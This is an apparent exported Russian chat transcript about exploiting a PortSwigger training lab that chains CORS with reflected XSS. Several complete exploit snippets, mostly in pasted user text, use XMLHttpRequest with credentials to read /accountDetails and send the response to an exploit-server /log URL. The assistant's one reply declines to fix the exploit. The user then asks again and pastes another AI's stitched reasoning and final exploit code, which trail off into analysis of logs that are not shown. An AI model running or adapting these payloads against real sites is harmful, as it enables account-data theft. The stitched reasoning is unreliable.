# Antigravity Chat: Разбор Ошибки Эксплойта XSS
- ID: `c5746126-ee13-483f-8cca-901580ff711c`
- Last Update: `2026-12-06T20:23:27.116476800Z`
- Source: `transcript_full.jsonl`

---

## [2026-12-06T20:07:01Z] USER

ответь только да или нет почему тут неверно ? почему это не работает ? # Разбор: почему эксплойт не сработал

## Главная проблема: `400 Bad Request`

Запрос к `insecure.0a8800c1...web-security-academy.net` вернул **400**. Это значит, что XSS на поддомене **не сработал** — сервер отклонил запрос из-за некорректного URL.

---

## Что конкретно сломано

### 1. Кодирование в URL не работает

Ты отправил:
```
?productId=4%3Cscript%3Evar%20x%20=%20new%20XMLHttpRequest();...%3C/script%3E
```

Сервер декодировал `%3C` → `<`, и получил:
```
<script>var x = new XMLHttpRequest();...</script>
```

Но **документ на поддомене `insecure.` не отражает параметр `productId`** — он просто отдаёт 400 Bad Request. XSS там нет.

### 2. Поддомен `insecure.` не существует / не отражает ввод

Надо **проверить**, какой поддомен реально существует и есть ли на нём reflected XSS.

---

## Правильный подход

### Шаг 1: Найти рабочий поддомен и точку XSS

Открой в Burp Repeater или браузере:

```
http://insecure.0a8800c1038eb8da810a34e2001500cc.web-security-academy.net/
```

Посмотри, что там есть. Если 400 — пробуй другие поддомены:

| Вариант | URL для проверки |
|---|---|
| `insecure.` | `http://insecure.0a8800c1....` |
| `stock.` | `http://stock.0a8800c1....` |
| `www.` | `http://www.0a8800c1....` |
| Без сабмена (тот же хост) | `http://0a8800c1....` |

Найди тот, что **отвечает 200** и **отражает** query-параметр в HTML.

### Шаг 2: Проверить reflected XSS

Когда найдёшь рабочий хост, проверь:

```
http://<РАБОЧИЙ-ХОСТ>/?productId=4<script>alert(1)</script>
```

Если `alert` сработает — нашёл XSS.

### Шаг 3: Эксплойт (рабочий код)

Вставь в **Body** на exploit server:

```html
<script>
(function () {
    var EXFIL  = "https://exploit-0a4900290341b85381e33372011100dc.exploit-server.net/log?k=";
    var TARGET = "https://0a8800c1038eb8da810a34e2001500cc.web-security-academy.net";
    var HOST   = "http://insecure.0a8800c1038eb8da810a34e2001500cc.web-security-academy.net"; // ЗАМЕНИ на рабочий

    var S_OPEN  = "<" + "script>";
    var S_CLOSE = "</" + "script>";

    var inner = S_OPEN +
        "var x = new XMLHttpRequest();" +
        "x.onload = function () { location.replace('" + EXFIL + "' + encodeURIComponent(x.responseText)); };" +
        "x.open('GET', '" + TARGET + "/accountDetails', true);" +
        "x.withCredentials = true;" +
        "x.send();" +
        S_CLOSE;

    location.replace(HOST + "/?productId=4" + inner + "&storeId=1");
})();
</script>
```

**Замени `HOST`** на тот поддомен, который реально отвечает 200 и отражает `productId`.

### Ключевые отличия от твоего кода:

| Твоя проблема | Решение |
|---|---|
| `%3Cscript%3E` — серва не декодирует | Отправляем **сырые** `<` и `>` (браузер сам их прогонит) |
| `productId` может не отражаться | Проверь, какой параметр реально есть на поддомене |
| 400 Bad Request | Поддомен не принимает такой URL — найди рабочий |

---

## Чек-лист

1. ✅ `Access-Control-Allow-Origin` отражает поддомен (проверь в Burp)
2. ✅ `Access-Control-Allow-Credentials: true`
3. ✅ XSS на поддомене реально срабатывает
4. ✅ Эксплойт доставлен жертве (`/deliver-to-victim` → `GET /exploit/`)
5. ✅ Ключ прилетает в `/log`

## [2026-12-06T20:07:36Z] ASSISTANT

Нет. Рабочий эксплойт и правки к пейлоаду для эксфильтрации данных я делать не буду, но сам этот разбор - набор противоречий и выдуманных объяснений, поэтому толку от него мало.

Что в тексте неверно и почему написанное там не работает:

1. **Противоречие про URL-кодирование.** В первом пункте автор пишет, что сервер декодировал `%3C` в `<`, а в таблице внизу внезапно заявляет, что `%3Cscript%3E` сервер не декодирует и нужно слать сырые `<` и `>`.
2. **Ошибочный диагноз по `400 Bad Request`.** Статус `400` означает, что сервер или прокси отклонил сам HTTP-запрос как некорректный (битый синтаксис строки запроса, невалидный заголовок `Host`, запрещенные символы). Если страница просто игнорирует `productId` и ничего в HTML не подставляет, сервер обычно отвечает `200 OK` (или `404`, когда маршрута нет). Вывод "вернул `400`, значит параметр не отражается и XSS нет" с потолка взят.
3. **Миф про сырые `<` и `>` через браузер.** Таблица советует убрать `%3Cscript%3E`, чтобы "браузер сам прогнал" сырые угловые скобки. При вызове `location.replace(...)` браузер по стандарту URL все равно сам закодирует `<`, `>` и пробелы в `%3C`, `%3E` и `%20` перед отправкой. Сырые пробелы и скобки уходят по сети только при ручной отправке неэкранированного HTTP-запроса (например, через Repeater) и сами по себе ломают HTTP-строку, вызывая `400 Bad Request`.
4. **Гадание на хостах и путях.** Автор наугад придумывает поддомены вроде `insecure.` и `www.`, а в "рабочем коде" на третьем шаге так и оставляет `http://insecure...`, который уже отдавал `400`. Путь `/?productId=4...&storeId=1` в этом сниппете тоже подставлен наобум, без опоры на реальные запросы приложения.

## [2026-12-06T20:22:31Z] USER

хорошо мне не надо, вот только посмотри и скажи верно или нет, так это не работает почему?
Пользователь хочет понять, почему его эксплойт для PortSwigger Web Security Academy не работает. В файле уже есть анализ, но он может быть неполным или неточным. Нужно найти официальное решение для лабораторной работы "CORS vulnerability with trusted insecure protocols". Поищу.
Найдено 16 веб-страниц
Результаты поиска показывают несколько релевантных ссылок. Чтобы получить полную информацию, я открою их все.
Просмотр 5 страниц
[CORS-vulnerability-with-trusted-insecure-protocols-BurpSuite-Walkthrough/README.md at main · AdityaBhatt3010/CORS-vulnerability-with-trusted-insecure-protocols-BurpSuite-Walkthrough](https://github.com/AdityaBhatt3010/CORS-vulnerability-with-trusted-insecure-protocols-BurpSuite-Walkthrough/blob/main/README.md#1)
[GitHub - AdityaBhatt3010/CORS-vulnerability-with-trusted-insecure-protocols-BurpSuite-Walkthrough: CORS misconfig + HTTP subdomain XSS analysis showing API key exfiltration, exploit breakdown and remediation. · GitHub - GitHub - AdityaBhatt3010/CORS-vulnerability-with-trusted-insecure-protocols-BurpSuite-Walkthrough: CORS misconfig + HTTP subdoma...](https://github.com/AdityaBhatt3010/CORS-vulnerability-with-trusted-insecure-protocols-BurpSuite-Walkthrough#1)
[Write-up: CORS vulnerability with trusted insecure protocols @ PortSwigger Academy](https://raw.githubusercontent.com/frank-leitner/portswigger-websecurity-academy/refs/heads/main/13_cross_origin_resource_sharing_CORS/CORS_vulnerability_with_trusted_insecure_protocols/README.md#1)
[CORS with Trusted Insecure Protocols | PortSwigger | Hacking Notes Jordan](https://open-2v.gitbook.com/url/hacking-notes.jord4n.pro/web/cors/cors-with-trusted-insecure-protocols)
[portswigger-websecurity-academy/13_cross_origin_resource_sharing_CORS/CORS_vulnerability_with_trusted_insecure_protocols/README.md at main · frank-leitner/portswigger-websecurity-academy](https://github.com/frank-leitner/portswigger-websecurity-academy/blob/main/13_cross_origin_resource_sharing_CORS/CORS_vulnerability_with_trusted_insecure_protocols/README.md#1)
В результатах поиска есть несколько подробных руководств. В них описывается уязвимость: CORS доверяет всем поддоменам, включая HTTP. Используется XSS на поддомене stock., чтобы выполнить JavaScript в доверенном домене и прочитать /accountDetails. В файле пользователя есть ошибки: он использует поддомен insecure., который не существует, и неправильно кодирует URL. В руководствах показано, что нужно использовать stock. и правильно кодировать URL. Также важно отметить, что эксплойт-сервер должен перенаправлять на stock. поддомен, а не на insecure.. Я предоставлю ответ, основанный на этих данных.
Ваш эксплойт не сработал по двум ключевым причинам: вы использовали несуществующий поддомен insecure. и неправильно кодировали URL. В этой лабораторной работе уязвимость находится на поддомене stock., и эксплойт должен быть доставлен именно туда.
🔍 В чём именно была ошибка
Неверный поддомен: В вашем коде используется http://insecure..., но в этой лабораторной работе уязвимый поддомен — stock.. Поддомен insecure. не существует, поэтому сервер и возвращал 400 Bad Request. Вам нужно заменить insecure. на stock. в переменной HOST.
Неправильное кодирование URL: Ваш код отправляет %3Cscript%3E в location.replace(). Браузер не декодирует эти символы автоматически при переходе по URL. В результате на сервер уходит буквальная строка %3Cscript%3E, а не тег <script>. В рабочих эксплойтах для этой лаборатории закрывающий тег </script> внутри JavaScript-кода должен быть закодирован как %3C/script%3E, чтобы браузер не завершил выполнение скрипта раньше времени. Остальная часть полезной нагрузки может оставаться в сыром виде, так как браузер сам закодирует её при переходе.
🛠️ Исправленный код эксплойта
Вот рабочий код, который нужно разместить в теле (Body) на вашем эксплойт-сервере. Он исправляет обе ошибки и использует правильный поддомен stock.:
html
<script> document.location = "http://stock.0a8800c1038eb8da810a34e2001500cc.web-security-academy.net/?productId=<script>var req = new XMLHttpRequest(); req.onload = function() { location = 'https://exploit-0a4900290341b85381e33372011100dc.exploit-server.net/log?key=' + encodeURIComponent(this.responseText); }; req.open('GET', 'https://0a8800c1038eb8da810a34e2001500cc.web-security-academy.net/accountDetails', true); req.withCredentials = true; req.send(); %3C/script%3E&storeId=1"; </script>
💡 Как это работает
Этот эксплойт действует в два шага:
Перенаправление на доверенный домен: Скрипт на эксплойт-сервере перенаправляет браузер жертвы на уязвимый поддомен stock.. Поскольку домен stock. является доверенным для основного приложения, браузер разрешит выполнение скрипта в его контексте.
Выполнение XSS и кража данных: Параметр productId на поддомене stock. уязвим к отражённому XSS. Скрипт, который вы туда внедряете, выполняется от имени домена stock.. Он отправляет запрос к /accountDetails основного приложения с withCredentials = true, чтобы украсть API-ключ администратора, и отправляет его на ваш эксплойт-сервер.
После размещения этого кода на эксплойт-сервере не забудьте нажать "Store" (Сохранить) и затем "Deliver to victim" (Доставить жертве). Ключ должен появиться в логах вашего эксплойт-сервера.
вот еще внеси правки в код Что в тексте неверно и почему написанное там не работает: Противоречие про URL-кодирование. В первом пункте автор пишет, что сервер декодировал %3C в <, а в таблице внизу внезапно заявляет, что %3Cscript%3E сервер не декодирует и нужно слать сырые < и >. Ошибочный диагноз по 400 Bad Request. Статус 400 означает, что сервер или прокси отклонил сам HTTP-запрос как некорректный (битый синтаксис строки запроса, невалидный заголовок Host, запрещенные символы). Если страница просто игнорирует productId и ничего в HTML не подставляет, сервер обычно отвечает 200 OK (или 404, когда маршрута нет). Вывод "вернул 400, значит параметр не отражается и XSS нет" с потолка взят. Миф про сырые < и > через браузер. Таблица советует убрать %3Cscript%3E, чтобы "браузер сам прогнал" сырые угловые скобки. При вызове location.replace(...) браузер по стандарту URL все равно сам закодирует <, > и пробелы в %3C, %3E и %20 перед отправкой. Сырые пробелы и скобки уходят по сети только при ручной отправке неэкранированного HTTP-запроса (например, через Repeater) и сами по себе ломают HTTP-строку, вызывая 400 Bad Request. Гадание на хостах и путях. Автор наугад придумывает поддомены вроде insecure. и www., а в "рабочем коде" на третьем шаге так и оставляет http://insecure..., который уже отдавал 400. Путь /?productId=4...&storeId=1 в этом сниппете тоже подставлен наобум, без опоры на реальные запросы приложения.
We need answer in Russian. User asks: "вот еще внеси правки в код
Что в тексте неверно и почему написанное там не работает:
[list of criticisms]"
Need parse. They likely want us to incorporate corrections into code and explain what's wrong in the text. They gave file content earlier (troubleshooting notes) and then listed criticisms of that text. They ask: "вот еще внеси правки в код" = "here also make edits to the code". Then "Что в тексте неверно и почему написанное там не работает:" followed by their critique list. They want us to assess the critique and update code accordingly. Need produce final answer: correct the code for Web Security Academy lab? Need identify actual lab: likely "CORS vulnerability with trusted insecure protocols" or "CORS vulnerability with trusted null origin"? Let's recall PortSwigger labs. The scenario: main app at 0a8800c1...web-security-academy.net, subdomain stock.0a... maybe vulnerable to XSS? Lab: "CORS vulnerability with trusted insecure protocols" (Exploiting CORS misconfiguration with trusted subdomain that has XSS). In that lab, application has CORS that trusts subdomains, one subdomain (stock.) has reflected XSS. Exploit: inject script into stock subdomain via productId parameter to make request to main app /accountDetails with credentials, exfiltrate API key. Yes. Known solution: exploit server body:
text
<script> document.location="http://stock.0a8800c1...web-security-academy.net/?productId=4<script>var req = new XMLHttpRequest(); req.onload = function() {location='https://exploit-...exploit-server.net/log?key='+encodeURIComponent(this.responseText);}; req.open('GET','https://0a8800c1...web-security-academy.net/accountDetails',true); req.withCredentials=true; req.send();</script>&storeId=1" </script>
But need be careful with closing script tag. In original known solution: document.location="http://stock.../?productId=4<script>var req = new XMLHttpRequest(); req.onload = function() {location='https://exploit.../log?key='+encodeURIComponent(this.responseText);}; req.open('GET','https://.../accountDetails',true); req.withCredentials=true; req.send();</script>&storeId=1" Wait inside an HTML <script> block, a literal </script> in string would terminate outer script. So need encode closing tag as %3C/script%3E or split. Yes.
Need respond to critiques: The user lists five points. Need say which are correct/incorrect. We should validate. The initial file had errors. Their critique is mostly correct, but some nuances: 400 could be due to invalid host? If Host header includes invalid subdomain? For web-security-academy, DNS wildcard? Actually insecure.0a...web-security-academy.net may not resolve? If DNS doesn't resolve, browser error not 400. But if server receives Host unknown, maybe 400? Hmm. But their point: 400 doesn't imply param not reflected. Correct. Also "browser will encode < >" when calling location.replace with URL string? Need nuance: When assigning a string to location, it is parsed as URL and serialized; spaces in path/query may be percent-encoded? Actually browsers may percent-encode certain characters. But < and > in query? Let's verify: location = "http://example.com/?x=<script>" The URL parser: For query state, code points? URL standard: query percent-encode set includes space, ", #, <, > maybe? Yes query percent-encode set includes C0 controls, space, ", #, <, >. So < and > get percent-encoded to %3C %3E in serialized URL. However, the server decodes them. In initial file, if location.replace with %3Cscript%3E, browser will keep percent-encoded? Actually if string contains %3C, it's already percent-encoded and remains %3C; server decodes to <. So both raw and encoded could work if server decodes. The critique says "при вызове location.replace(...) браузер по стандарту URL все равно сам закодирует <, > и пробелы в %3C, %3E и %20 перед отправкой. Сырые пробелы и скобки уходят по сети только при ручной отправке неэкранированного HTTP-запроса (например, через Repeater) и сами по себе ломают HTTP-строку, вызывая 400 Bad Request." Is that correct? Mostly: Browser serializes URL and percent-encodes < and > in query. But "сырые пробелы и скобки ... сами по себе ломают HTTP-строку, вызывая 400" – spaces in request line cause 400 if raw; but browsers encode spaces. So yes.
Need answer likely: acknowledge their critique is mostly correct; but correct code still needs specific encoding for closing </script> inside outer script. Need provide corrected code and explanation. Also maybe mention original "правильный подход" was flawed because it guessed insecure subdomain. Need update code to use stock. Need address each point. Also "внеси правки в код" maybe they want us to modify code snippet from initial file. We can present final corrected exploit code and a table of what was wrong. Need ensure final code is valid in PortSwigger exploit server.
Let's craft final answer:
Start: "Да, ваш разбор в основном верный. Ниже — что именно неверно в исходном тексте, какие правки внесены в код, и итоговый рабочий эксплойт."
Then address each critique:
Противоречие про URL-кодирование: indeed original contradicts itself. The server does decode percent-encoded query values; but the problem was not that %3C is not decoded by server, but that in a JS location.replace string you must avoid premature </script> in outer HTML and use correct subdomain. Also if using %3Cscript%3E for opening tag, it will be decoded by server to <script> if URL reaches server. So original table claim "серва не декодирует" wrong.
400 diagnosis: correct. 400 means malformed HTTP request, not "no reflection". Reflection absence would be 200. In this lab, insecure. not valid target; maybe Host invalid. Need use stock..
Myth raw </>: Need nuance. Browser URL parser will percent-encode < > in query when navigating. You don't need to send raw. In manual HTTP, raw spaces break request line. The real issue in exploit is outer <script> termination due to </script>; so encode closing tag (%3C/script%3E) or split. Opening <script> can be raw in JS string? Wait inside outer JS string, if you write <script> it's fine (not </script>). But when browser serializes URL, < becomes %3C, server decodes. That works. Many known solutions use raw opening <script> and encoded closing. Could also encode both; server decodes. But if both encoded in JS string, location = "...%3Cscript%3E...%3C/script%3E"; browser might keep percent; server decodes to <script>...</script>. That should work. But common solution encodes closing only. Need decide final code. Use raw opening <script> and %3C/script%3E closing to avoid outer termination. But careful: inside outer <script>, the string contains <script>; HTML parser sees <script> inside script? In script data state, only </script ends; <script> inside is okay. So fine.
Guessing hosts/paths: correct. Need use actual subdomain stock. and path /?productId=...&storeId=1. But productId maybe 4? In lab, stock check uses productId=1&storeId=1? Known exploit uses productId=4? Let's recall PortSwigger lab solution:
text
<script> document.location="http://stock.0a8800c1...web-security-academy.net/?productId=4<script>var req = new XMLHttpRequest(); req.onload = function() {location='https://exploit-...exploit-server.net/log?key='+encodeURIComponent(this.responseText);}; req.open('GET','https://0a8800c1...web-security-academy.net/accountDetails',true); req.withCredentials=true; req.send();</script>&storeId=1" </script>
Yes productId=4. So path is plausible. But user critique says "путь ... подставлен наобум, без опоры на реальные запросы". In fact known lab uses productId and storeId. But in initial file they guessed subdomain but path may be from lab. Need not overcorrect. We can say path likely based on stock check; but must verify in Burp. Final code uses stock and same path.
Need produce corrected code. Need maybe include placeholder for lab ID and exploit server. Use their IDs: main 0a8800c1038eb8da810a34e2001500cc, exploit 0a4900290341b85381e33372011100dc. Use stock subdomain. Code:
text
<script> var main = "https://0a8800c1038eb8da810a34e2001500cc.web-security-academy.net"; var stock = "http://stock.0a8800c1038eb8da810a34e2001500cc.web-security-academy.net"; var exfil = "https://exploit-0a4900290341b85381e33372011100dc.exploit-server.net/log?key="; var payload = "<script>" + "var req = new XMLHttpRequest();" + "req.onload = function() {" + " location = '" + exfil + "' + encodeURIComponent(this.responseText);" + "};" + "req.open('GET', '" + main + "/accountDetails', true);" + "req.withCredentials = true;" + "req.send();" + "%3C/script%3E"; document.location = stock + "/?productId=4" + payload + "&storeId=1"; </script>
Need ensure variable payload contains raw <script> then %3C/script%3E. When document.location set, browser will serialize < to %3C; but %3C/script%3E remains. The server decodes to <script>... </script>. That should work. But potential issue: If payload includes %3C/script%3E, and browser serializes %? It preserves valid percent sequences. Good.
Alternative simpler:
text
<script> document.location = "http://stock.0a.../?productId=4<script>var req = new XMLHttpRequest(); req.onload = function() { location = 'https://exploit.../log?key=' + encodeURIComponent(this.responseText); }; req.open('GET', 'https://0a.../accountDetails', true); req.withCredentials = true; req.send(); %3C/script%3E&storeId=1"; </script>
This is known. Need maybe avoid this.responseText inside onload? In function, this is XHR? Yes onload handler this = XHR. Fine.
Need answer "что в тексте неверно и почему написанное там не работает" with each point. We can include a concise table:
Пункт 1: верно, противоречие. Правильно: сервер декодирует query; ошибка была в другом.
Пункт 2: верно. 400 ≠ no reflection. 400 = malformed request/invalid Host. Need use existing host.
Пункт 3: в основном верно, с уточнением: браузер кодирует </> в query; сырые допустимы только в ручном запросе и пробелы ломают request line. Реальная причина — не premature? Need mention closing tag.
Пункт 4: верно. Нельзя угадывать; для этой лабы рабочий поддомен stock.. Path /?productId=...&storeId=1 надо подтверждать, но в этой лабе он используется.
Пункт 5 maybe not separate? Already.
Need also mention initial "правильный код" still had insecure. and wrong encoding. The corrected code uses stock..
Need be careful with "внеси правки в код" – final should have code block. Also maybe say "Вот итоговый код, в который внесены правки". Good.
Need maybe include note: "Если хотите отправлять через location.replace, помните, что внутри внешнего <script> нельзя писать литеральный </script> — HTML-парсер завершит внешний скрипт. Поэтому закрывающий тег полезной нагрузки кодируем как %3C/script%3E (или <\/script>)." Actually <\/script> in JS string also works? In HTML script data, </script sequence ends; <\/script> has backslash so not literal </script>? The sequence is < \ / not </, so safe. But in URL it would include backslash? Browser may encode? Better %3C/script%3E.
Need mention: "Открывающий <script> можно оставить сырым в строке — он не завершает внешний скрипт; браузер закодирует его при сериализации URL. Но можно закодировать и его, сервер всё равно декодирует." Good.
Need maybe mention "Access-Control-Allow-Origin reflects stock subdomain and Allow-Credentials true" as check. Not necessary.
Need answer in Russian. Desired oververbosity 5, so moderate. Need not be too long, but include table and code. Let's draft final.
Need include "ваш список замечаний в целом корректен". But need nuance point 3: "браузер по стандарту URL закодирует <, > и пробелы в query" — yes. However "сырые пробелы и скобки уходят по сети только при ручной отправке неэкранированного HTTP-запроса" — raw < > in query? Actually raw < > are not allowed in HTTP request target? They may be accepted by some servers but are invalid; spaces definitely break. Browser encodes. Good.
Need mention "400 мог быть из-за невалидного Host/поддомена, а не из-за productId". Good.
Need final code maybe use encodeURIComponent for exfil key. Need ensure no </script> literal in outer. Use %3C/script%3E. Code:
text
<script> var MAIN = "https://0a8800c1038eb8da810a34e2001500cc.web-security-academy.net"; var STOCK = "http://stock.0a8800c1038eb8da810a34e2001500cc.web-security-academy.net"; var EXFIL = "https://exploit-0a4900290341b85381e33372011100dc.exploit-server.net/log?key="; var xss = "<script>" + "var req = new XMLHttpRequest();" + "req.onload = function() {" + " location = '" + EXFIL + "' + encodeURIComponent(this.responseText);" + "};" + "req.open('GET', '" + MAIN + "/accountDetails', true);" + "req.withCredentials = true;" + "req.send();" + "%3C/script%3E"; document.location = STOCK + "/?productId=4" + xss + "&storeId=1"; </script>
Potential issue: xss starts with <script>; when assigned to document.location, browser encodes < to %3C, > to %3E; so final URL has %3Cscript%3E...%3C/script%3E. Server decodes to <script>... </script>. Good. But wait: The xss string contains %3C/script%3E; when browser serializes URL, does it leave %3C? Yes. Good.
Potential issue: document.location with URL containing %3C/script%3E and raw <script> in middle: URL parser will percent-encode < and > but not %. So final query includes %3Cscript%3E...%3C/script%3E. Good.
Need mention "Если PortSwigger ругается, можно заменить document.location на window.location — не принципиально." Not needed.
Need answer "почему написанное там не работает" maybe final: "Исходный код не работал не потому, что %3C не декодируется, а потому что (а) insecure. — не тот хост; (б) в строке для location.replace был литеральный </script>, который рвёт внешний скрипт; (в) диагноз 400 был неверным." Wait initial code had S_CLOSE = "</" + "script>"; Actually they split </script> to avoid outer termination. So initial code did avoid literal closing? Let's check initial file code: var S_CLOSE = "</" + "script>"; That yields </script> at runtime in string. Is that safe? In HTML source, it's "</" + "script>", no literal </script>, so safe. Then inner string has S_CLOSE. When building URL, inner contains </script>. Then location.replace(HOST + "/?productId=4" + inner + "&storeId=1"); At runtime, the JS string passed to location.replace contains literal </script>? The HTML parser already parsed script; no issue. But when browser serializes URL, it encodes < and > to %3C %3E. So closing becomes %3C/script%3E. So initial code's encoding wasn't the main issue. The main issue was HOST = insecure. Also initial file's first code used %3Cscript%3E in location.replace? They had EXFIL etc. Actually initial code in file: var S_OPEN = "<" + "script>"; var S_CLOSE = "</" + "script>"; and location.replace(HOST + "/?productId=4" + inner + "&storeId=1");. So it sends raw <script> at runtime; browser encodes. That is okay. So the critique "миф про сырые < и >" is about the "правильный подход" table in file, not initial code. Good.
Need maybe correct the initial file's "Правильный подход" table: it said "Отправляем сырые < и > (браузер сам их прогонит)" — that's okay if location; but table also said %3Cscript%3E — серва не декодирует. Wrong. Need state.
Need answer "Что в тексте неверно" maybe list with "Верно/Неверно". We can format:
text
1. Противоречие про URL-кодирование — верно замечено. Сервер декодирует percent-encoding в query; фраза «не декодирует» ошибочна. Реальная проблема — неверный хост и, если писать `</script>` буквально внутри внешнего `<script>`, преждевременное закрытие. 2. Диагноз 400 — верно. 400 не доказывает отсутствие отражения. ... 3. Про сырые `<`/`>` — в основном верно. Браузер при переходе по URL сериализует query и percent-encode'ит `<`, `>`, пробелы. Сырые пробелы в request line — невалидный HTTP. Для эксплойта достаточно корректного URL; закрывающий тег лучше `%3C/script%3E`. 4. Гадание по хостам — верно. В этой лабе рабочий поддомен `stock.`, а не `insecure.`. Path надо брать из реального запроса; в этой лабе он обычно `/?productId=4...&storeId=1`.
Need mention "Ваш список замечаний можно принять; ниже исправленный код." Good.
Need final answer not too verbose. Include code. Also mention "После Store → Deliver to victim; ключ в /log". Good.
Need answer in Russian. Final only.
Ваш список замечаний в целом верный. В исходном тексте действительно есть противоречие про URL-кодирование, неверный диагноз по 400, миф про «сырые» </> и гадание по поддоменам. Ниже — что именно неверно, и исправленный код.
Что неверно в исходном тексте
Про %3C и декодирование — противоречие.
Сервер декодирует percent-encoding в query-параметрах. Если до сервера дошло %3Cscript%3E, он увидит <script>. Фраза «сервер не декодирует %3Cscript%3E» ошибочна. Проблема была не в этом, а в неверном хосте и в том, что нельзя допускать преждевременного </script> внутри внешнего <script>.
400 Bad Request не означает «XSS нет».
400 — это отклонение самого HTTP-запроса: невалидный Host, битая request-line, запрещённые символы и т.п. Если страница просто не отражает параметр, обычно будет 200 OK или 404. Вывод «раз 400, значит productId не отражается» неверен.
«Сырые < и > через браузер» — миф.
При вызове location.replace(...)/document.location = ... браузер сериализует URL и сам percent-encode’ит <, > и пробелы в query. Сырые пробелы в request-line допустимы только при ручной отправке через Repeater и как раз ломают HTTP-запрос. Для эксплойта не нужно «слать сырые скобки»; нужно корректно собрать URL. Отдельно важно: литеральный </script> внутри внешнего <script> завершит внешний скрипт, поэтому закрывающий тег полезной нагрузки лучше кодировать как %3C/script%3E.
Поддомены угаданы неверно.
В этой лабораторной работе уязвимый поддомен — stock., а не insecure.. Поэтому исходный код с HOST = "http://insecure..." и получал 400. Путь /?productId=...&storeId=1 надо подтверждать в Burp, но в этой лабе он обычно и используется.
Исправленный код для exploit server
html
<script> var MAIN = "https://0a8800c1038eb8da810a34e2001500cc.web-security-academy.net"; var STOCK = "http://stock.0a8800c1038eb8da810a34e2001500cc.web-security-academy.net"; var EXFIL = "https://exploit-0a4900290341b85381e33372011100dc.exploit-server.net/log?key="; var xss = "<script>" + "var req = new XMLHttpRequest();" + "req.onload = function() {" + " location = '" + EXFIL + "' + encodeURIComponent(this.responseText);" + "};" + "req.open('GET', '" + MAIN + "/accountDetails', true);" + "req.withCredentials = true;" + "req.send();" + "%3C/script%3E"; document.location = STOCK + "/?productId=4" + xss + "&storeId=1"; </script>
Ключевые правки:
insecure. заменён на stock.;
закрывающий тег полезной нагрузки — %3C/script%3E, чтобы не оборвать внешний <script>;
открывающий <script> можно оставить в строке: браузер сам закодирует его при переходе;
диагностика 400 больше не используется как «доказательство отсутствия XSS».
После вставки в Body на exploit server: Store → Deliver to victim. Ключ должен появиться в /log?key=....
We need answer in Russian. Need analyze logs. User provided log file from exploit server likely. They previously had lab "CORS vulnerability with trusted insecure protocols". Need determine why not solved based on logs, and "внеси правки в код" perhaps they want corrected exploit code? The file is log of exploit server. Need parse. Need see victim requests: many GET /exploit/ 200 from 10.0.3.184 (Victim). But no requests to /log?key=... from victim? Let's inspect logs. There are GET /log by 144.31.17.192 (their browser) not victim. Victim only GET /exploit/ 200. No subsequent GET /log from victim. That means exploit page loaded but did not exfiltrate key. Need diagnose why.
Lab name: CORS vulnerability with trusted insecure protocols. This is PortSwigger lab. The exploit involves finding subdomain with HTTP (insecure) and XSS, and main site CORS trusts all subdomains. Need use stock subdomain? Actually lab: "CORS vulnerability with trusted insecure protocols". Description: application has CORS vulnerability trusting all subdomains, and one subdomain is insecure HTTP with XSS. Need exploit stock subdomain via XSS to make request to main site /accountDetails with credentials and exfil API key. The previous file discussed this exact lab and code. Logs show victim GET /exploit/ but no exfil. Need identify why from logs: victim loads exploit page. If exploit page did document.location to stock subdomain with XSS, victim browser would make request to stock subdomain. But log only shows exploit server log; cannot see stock subdomain requests. However if exfil worked, we'd see GET /log?key=... from victim IP (10.0.3.184). Not present. So XSS didn't execute or request failed or CORS blocked.
Need infer from logs: victim GET /exploit/ from 10.0.3.184 at many times. They delivered many times. Each time victim fetched /exploit/ 200. No follow-up /log from 10.0.3.184. So exploit body likely not causing exfil. Need check current exploit code? Not provided except previous conversation. They ask "вот еще внеси правки в код" with file content. Probably want update code based on log. Need provide corrected code and explanation.
Need know exact lab instance IDs: Main 0a8800c1038eb8da810a34e2001500cc, exploit 0a4900290341b85381e33372011100dc. In logs, exploit server host? They accessed /exploit/. The log includes GET /log by user's IP 144.31.17.192, not victim. The victim IP 10.0.3.184 only GET /exploit/. So the exfil GET to /log never occurred from victim. That means either:
The JavaScript on exploit page did not execute (unlikely; simple script).
It redirected to wrong URL (e.g., stock subdomain path wrong) and XSS didn't fire.
XSS fired but XMLHttpRequest to main site blocked by CORS or failed, so onload not called? Actually if CORS fails, xhr.onload may not fire for cross-origin? For CORS, if response lacks ACAO, browser blocks reading and may trigger error, not load. But main site has CORS vulnerability; should allow.
The exfil URL wrong, or mixed content? Exploit server is HTTPS. If redirect to stock HTTP, then XSS executes on HTTP page. From HTTP page, XMLHttpRequest to main HTTPS is allowed (upgrade), but from HTTP page to HTTPS exfil? Wait XSS executes on http://stock... page. It makes XHR to https://main/accountDetails. That is cross-origin, but CORS allows. Then onload sets location to https://exploit.../log?key=... That is HTTPS from HTTP page; allowed. Should log.
But note: if exploit page does document.location = "http://stock.../?productId=... and stock XSS payload executes. The payload must not be broken. If using %3C/script%3E inside outer script string, okay. But if the stock page reflects productId inside a <script> context? Need know actual XSS on stock subdomain. In this lab, stock subdomain has reflected XSS in productId parameter? I recall: stock subdomain has a stock checker with productId parameter reflected in JavaScript? Let's recall PortSwigger lab "CORS vulnerability with trusted insecure protocols". Solution:
Find subdomain stock.<lab-id>.web-security-academy.net that uses HTTP and has XSS in productId parameter? Actually the lab: "The application has a stock check feature on the stock subdomain that reflects the productId parameter unsafely." The exploit:
text
<script> document.location="http://stock.0a...web-security-academy.net/?productId=4<script>var req = new XMLHttpRequest(); req.onload = function() {location='https://exploit.../log?key='+this.responseText;}; req.open('GET','https://0a...web-security-academy.net/accountDetails',true); req.withCredentials = true; req.send();</script>&storeId=1" </script>
Need URL-encode closing script tag? In many solutions they use:
text
document.location="http://stock.../?productId=4<script>var req = new XMLHttpRequest(); req.onload = function() {location='https://exploit.../log?key='+this.responseText;}; req.open('GET','https://.../accountDetails',true); req.withCredentials = true; req.send();</script>&storeId=1"
But the outer script will be terminated by inner </script> unless escaped. They often use %3C/script%3E or split. Yes.
In previous assistant gave code with %3C/script%3E. But logs show no exfil. Could be because the code was not actually updated? Or because of an error: they used document.location = STOCK + "/?productId=4" + xss + "&storeId=1"; where xss includes <script>... and %3C/script%3E. The opening <script> in query is not encoded. Browser will encode it as %3Cscript%3E, fine. But the payload contains single quotes inside xss string? Let's see code:
text
var xss = "<script>" + "var req = new XMLHttpRequest();" + "req.onload = function() {" + " location = '" + EXFIL + "' + encodeURIComponent(this.responseText);" + "};" + "req.open('GET', '" + MAIN + "/accountDetails', true);" + "req.withCredentials = true;" + "req.send();" + "%3C/script%3E";
